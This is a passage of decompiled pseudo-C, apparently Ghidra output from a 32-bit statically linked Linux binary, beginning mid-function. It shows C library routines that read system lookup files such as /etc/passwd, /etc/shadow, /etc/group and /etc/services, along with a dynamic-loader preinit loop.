            *(int *)(param_2 + 0x18) = *(int *)(param_2 + 0x18) + -2;
            iVar5 = FUN_080c4140(local_28,piVar2,puVar3);
            if (iVar5 < 1) goto LAB_08109d50;
            iVar6 = *(int *)(param_2 + 0x10);
            iVar9 = *(int *)(param_2 + 0x18);
            iVar8 = 0x1fd;
            if (0x1fc < iVar5) {
              iVar8 = iVar5;
            }
            iVar8 = iVar8 + 3 + *(int *)(param_2 + 0x14);
            *(int *)(param_2 + 0x14) = iVar8;
            iVar8 = FUN_08082dd0(iVar6,iVar8);
            *(int *)(param_2 + 0x10) = iVar8;
            if (iVar8 == 0) goto LAB_08109f23;
            iVar9 = iVar9 - iVar6;
            *(int *)(param_2 + 0x18) = iVar8 + 1 + iVar9;
            *(undefined1 *)(iVar8 + iVar9) = 0x20;
            FUN_0808e400(*(undefined4 *)(param_2 + 0x18),local_28[0],iVar5 + 1);
            *(int *)(param_2 + 0x18) = *(int *)(param_2 + 0x18) + iVar5;
            if (iVar5 == 1) goto LAB_08109d50;
          }
LAB_08109d43:
          if (bVar1) goto LAB_08109d50;
        }
        goto LAB_08109c60;
      }
      iVar9 = *(int *)(param_2 + 0x18);
      iVar6 = *(int *)(param_2 + 0x10);
      iVar8 = iVar5 * 2 - iVar4;
      if (iVar8 < 0x200) {
        iVar8 = 0x200;
      }
      iVar8 = iVar8 + *(int *)(param_2 + 0x14);
      *(int *)(param_2 + 0x14) = iVar8;
      iVar8 = FUN_08082dd0(iVar6,iVar8);
      *(int *)(param_2 + 0x10) = iVar8;
      if (iVar8 == 0) {
LAB_08109f23:
        FUN_08082ae0(iVar6);
        FUN_08082ae0(local_28[0]);
        FUN_08072c70(puVar3);
        uVar7 = 0xffffffff;
        goto LAB_08109ecb;
      }
      iVar8 = iVar8 + (iVar9 - iVar6);
      *(int *)(param_2 + 0x18) = iVar8;
      FUN_0808e400(iVar8,local_28[0] + 1 + iVar4,iVar5 - iVar4);
      *(int *)(param_2 + 0x18) = *(int *)(param_2 + 0x18) + (iVar5 - iVar4) + -1;
      if (iVar5 != 1) {
        bVar1 = true;
        goto LAB_08109cf0;
      }
LAB_08109d50:
      *(undefined4 *)(param_2 + 0x1c) = 1;
      *(undefined4 *)(param_2 + 0x18) = *(undefined4 *)(param_2 + 0x10);
      FUN_08082ae0(local_28[0]);
      FUN_08072c70(puVar3);
      uVar7 = 1;
      goto LAB_08109d7b;
    }
    uVar7 = 0xfffffffe;
    if (*(int *)(*in_GS_OFFSET + -0x10) == 0xb) goto LAB_08109d7b;
  }
  uVar7 = 0xffffffff;
LAB_08109d7b:
  if (local_28[2] != in_GS_OFFSET[5]) {
    FUN_08096780();
  }
  return uVar7;
}

// ---- FUN_0810a680 @ 0810a680 ----
void FUN_0810a680(void)

{
  FUN_08116ec0(4,"/etc/networks");
  return;
}

// ---- FUN_0810a6d0 @ 0810a6d0 ----
int FUN_0810a6d0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
                undefined4 param_5)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810a6dd;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,4,"/etc/networks",param_4,param_5);
  if (iVar1 == 1) {
    iVar1 = FUN_0810a550(param_3,param_4,param_5);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_0810ad30 @ 0810ad30 ----
int FUN_0810ad30(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810ad3d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,5,"/etc/protocols",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0810abd0(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_0810aec0 @ 0810aec0 ----
int FUN_0810aec0(int param_1,int param_2,undefined4 param_3,undefined4 param_4,undefined4 param_5)

{
  int iVar1;
  int iVar2;
  int *in_GS_OFFSET;
  
  iVar1 = FUN_081170a0("/etc/protocols");
  if (iVar1 == 0) {
    iVar1 = -2;
    if (*(int *)(*in_GS_OFFSET + -0x10) != 0xb) {
      iVar1 = -1;
    }
    return iVar1;
  }
  do {
    iVar2 = FUN_0810abd0(param_4,param_5);
    if (iVar2 != 1) break;
  } while (*(int *)(param_2 + 8) != param_1);
  FUN_08072c70(iVar1);
  return iVar2;
}

// ---- FUN_0810b0d0 @ 0810b0d0 ----
int FUN_0810b0d0(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810b0dd;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,6,"/etc/passwd",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0810af70(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_0810b240 @ 0810b240 ----
int FUN_0810b240(int param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4,
                undefined4 param_5)

{
  int iVar1;
  int iVar2;
  int *in_GS_OFFSET;
  
  iVar1 = FUN_081170a0("/etc/passwd");
  if (iVar1 == 0) {
    iVar1 = -2;
    if (*(int *)(*in_GS_OFFSET + -0x10) != 0xb) {
      iVar1 = -1;
    }
    return iVar1;
  }
  do {
    iVar2 = FUN_0810af70(param_4,param_5);
    if (iVar2 != 1) break;
  } while ((param_2[2] != param_1) || ((*(char *)*param_2 - 0x2bU & 0xfd) == 0));
  FUN_08072c70(iVar1);
  return iVar2;
}

// ---- FUN_0810b750 @ 0810b750 ----
int FUN_0810b750(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810b75d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,8,"/etc/services",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0810b5f0(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_0810b900 @ 0810b900 ----
int FUN_0810b900(int param_1,int param_2,int param_3,undefined4 param_4,undefined4 param_5,
                undefined4 param_6)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int *in_GS_OFFSET;
  
  iVar1 = FUN_081170a0("/etc/services");
  if (iVar1 == 0) {
    iVar1 = -2;
    if (*(int *)(*in_GS_OFFSET + -0x10) != 0xb) {
      iVar1 = -1;
    }
    return iVar1;
  }
  while (iVar2 = FUN_0810b5f0(param_5,param_6), iVar2 == 1) {
    if ((*(int *)(param_3 + 8) == param_1) &&
       ((param_2 == 0 ||
        (iVar3 = thunk_FUN_08084380(*(undefined4 *)(param_3 + 0xc),param_2), iVar3 == 0)))) break;
  }
  FUN_08072c70(iVar1);
  return iVar2;
}

// ---- FUN_0810bb40 @ 0810bb40 ----
int FUN_0810bb40(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810bb4d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,9,"/etc/gshadow",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0810b9e0(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_0810be10 @ 0810be10 ----
int FUN_0810be10(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810be1d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,10,"/etc/shadow",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0810bcb0(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_0810c210 @ 0810c210 ----
int __regparm3
FUN_0810c210(undefined4 param_1,undefined4 param_2,undefined4 param_3,uint param_4,int *param_5)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 uVar3;
  int *in_GS_OFFSET;
  undefined4 *puVar4;
  undefined4 local_2c;
  undefined4 local_28;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810c21b;
  local_20 = in_GS_OFFSET[5];
  if (param_4 < 2) {
    *param_5 = 0x22;
    iVar2 = -2;
  }
  else {
    uVar1 = *(undefined4 *)(*in_GS_OFFSET + -0x10);
    puVar4 = &local_2c;
    do {
      iVar2 = FUN_081171a0(param_1,param_3,param_4,puVar4,puVar4,param_2);
      if (iVar2 == 2) {
        *(undefined4 *)(*in_GS_OFFSET + -0x10) = uVar1;
        iVar2 = 0;
        goto LAB_0810c2bc;
      }
      if (iVar2 != 0) break;
      uVar3 = FUN_0810bf80(param_3,param_2,param_3,param_4,param_5);
      iVar2 = FUN_08117120(param_1,local_2c,local_28,uVar3);
      if (iVar2 == 0) {
        *(undefined4 *)(*in_GS_OFFSET + -0x10) = uVar1;
        iVar2 = 1;
        goto LAB_0810c2bc;
      }
    } while (iVar2 == 0x16);
    *param_5 = iVar2;
    iVar2 = (iVar2 != 0x22) - 2;
  }
LAB_0810c2bc:
  if (local_20 == in_GS_OFFSET[5]) {
    return iVar2;
  }
  FUN_08096780();
}

// ---- FUN_0810c370 @ 0810c370 ----
int FUN_0810c370(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int in_GS_OFFSET;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810c37d;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar1 = FUN_08116ce0(&local_24,7,"/etc/rpc",param_4,0);
  if (iVar1 == 1) {
    iVar1 = FUN_0810c210(param_3,param_4);
    FUN_08116e70(local_24);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  FUN_08096780();
}

// ---- FUN_0810c500 @ 0810c500 ----
int FUN_0810c500(int param_1,int param_2,undefined4 param_3,undefined4 param_4,undefined4 param_5)

{
  int iVar1;
  int iVar2;
  int *in_GS_OFFSET;
  
  iVar1 = FUN_081170a0("/etc/rpc");
  if (iVar1 == 0) {
    iVar1 = -2;
    if (*(int *)(*in_GS_OFFSET + -0x10) != 0xb) {
      iVar1 = -1;
    }
    return iVar1;
  }
  do {
    iVar2 = FUN_0810c210(param_4,param_5);
    if (iVar2 != 1) break;
  } while (*(int *)(param_2 + 8) != param_1);
  FUN_08072c70(iVar1);
  return iVar2;
}

// ---- FUN_0810c5b0 @ 0810c5b0 ----
int FUN_0810c5b0(undefined4 param_1,int param_2,int *param_3,int *param_4,int *param_5,int param_6,
                int *param_7)

{
  int *piVar1;
  bool bVar2;
  char cVar3;
  byte *pbVar4;
  int iVar5;
  int iVar6;
  int *piVar7;
  int *in_GS_OFFSET;
  int local_47c;
  undefined4 local_460;
  undefined4 local_45c;
  undefined1 local_458 [8];
  int local_450;
  int *local_44c;
  undefined1 local_448 [12];
  undefined1 *local_43c;
  undefined4 local_438;
  undefined1 local_42c [1036];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x810c5bd;
  local_20 = in_GS_OFFSET[5];
  pbVar4 = (byte *)FUN_081170a0("/etc/group");
  if (pbVar4 == (byte *)0x0) {
    iVar5 = *(int *)(*in_GS_OFFSET + -0x10);
    *param_7 = iVar5;
    iVar5 = (iVar5 != 0xc) - 2;
  }
  else {
    local_460 = 0;
    local_45c = 0;
    local_47c = *param_5;
    local_438 = 0x400;
    bVar2 = false;
    local_43c = local_42c;
LAB_0810c680:
    FUN_0810f1a0(pbVar4,local_448);
    iVar5 = FUN_080c4140(&local_460,&local_45c,pbVar4);
    if (-1 < iVar5) {
      iVar6 = FUN_081173c0(local_460,local_458,local_43c,local_438,param_7);
      iVar5 = local_450;
      if (iVar6 == -1) {
        cVar3 = FUN_080ceb40(&local_43c);
        if (cVar3 == '\0') {
LAB_0810c868:
          bVar2 = true;
          iVar5 = -2;
          *param_7 = 0xc;
          goto LAB_0810c811;
        }
        FUN_0810f420(pbVar4,local_448);
      }
      else if ((0 < iVar6) && (local_450 != param_2)) {
        iVar6 = *local_44c;
        piVar7 = local_44c;
        while (iVar6 != 0) {
          iVar6 = thunk_FUN_08084380(iVar6,param_1);
          if (iVar6 == 0) {
            iVar6 = *param_3;
            if (iVar6 == *param_4) {
              if (param_6 < 1) {
                iVar5 = iVar6 * 2;
              }
              else {
                if (iVar6 == param_6) {
                  iVar5 = 1;
                  goto LAB_0810c811;
                }
                iVar5 = iVar6 * 2;
                if (param_6 < iVar6 * 2) {
                  iVar5 = param_6;
                }
              }
              local_47c = FUN_08082dd0(local_47c,iVar5 * 4);
              if (local_47c == 0) goto LAB_0810c868;
              *param_5 = local_47c;
              *param_4 = iVar5;
              iVar6 = *param_3;
              iVar5 = local_450;
            }
            bVar2 = true;
            *(int *)(local_47c + iVar6 * 4) = iVar5;
            *param_3 = iVar6 + 1;
            break;
          }
          piVar1 = piVar7 + 1;
          piVar7 = piVar7 + 1;
          iVar6 = *piVar1;
        }
      }
      goto LAB_0810c680;
    }
    iVar5 = 1;
    if ((*pbVar4 & 0x10) == 0) {
      bVar2 = true;
      iVar5 = *(int *)(*in_GS_OFFSET + -0x10);
      *param_7 = iVar5;
      iVar5 = (iVar5 != 0xc) - 2;
    }
LAB_0810c811:
    if (local_43c != local_42c) {
      FUN_08082ae0(local_43c);
    }
    FUN_08082ae0(local_460);
    FUN_08072c70(pbVar4);
    if (!bVar2) {
      iVar5 = 0;
    }
  }
  if (local_20 == in_GS_OFFSET[5]) {
    return iVar5;
  }
  FUN_08096780();
}

// ---- FUN_0810dc20 @ 0810dc20 ----
void FUN_0810dc20(int *param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *puVar1;
  int iVar2;
  uint uVar3;
  undefined4 *puVar4;
  char *pcVar5;
  int iVar6;
  
  iVar6 = param_1[0x28];
  iVar2 = param_1[0x29];
  if (DAT_081a17ec != 0) {
    FUN_0810daf0(param_4);
    DAT_081a17ec = 0;
  }
  if (((iVar6 != 0) && (iVar2 != 0)) && (uVar3 = *(uint *)(iVar2 + 4) >> 2, uVar3 != 0)) {
    if ((DAT_081a19d0 & 2) != 0) {
      pcVar5 = (char *)param_1[1];
      if (*(char *)param_1[1] == '\0') {
        pcVar5 = *(char **)PTR_PTR_08190d2c;
        if (*(char **)PTR_PTR_08190d2c == (char *)0x0) {
          pcVar5 = "<main program>";
        }
      }
      FUN_0809f7e0("\ncalling preinit: %s\n\n",pcVar5);
    }
    puVar4 = (undefined4 *)(*param_1 + *(int *)(iVar6 + 4));
    puVar1 = puVar4 + uVar3;
    do {
      (*(code *)*puVar4)(param_2,param_3,param_4);
      puVar4 = puVar4 + 1;
    } while (puVar1 != puVar4);
  }
  if (param_1[0x5c] != 0) {
    iVar6 = param_1[0x5c] + -1;
    do {
      iVar6 = iVar6 + -1;
      FUN_0810daf0(param_4);
    } while (iVar6 != -1);
  }
  return;
}
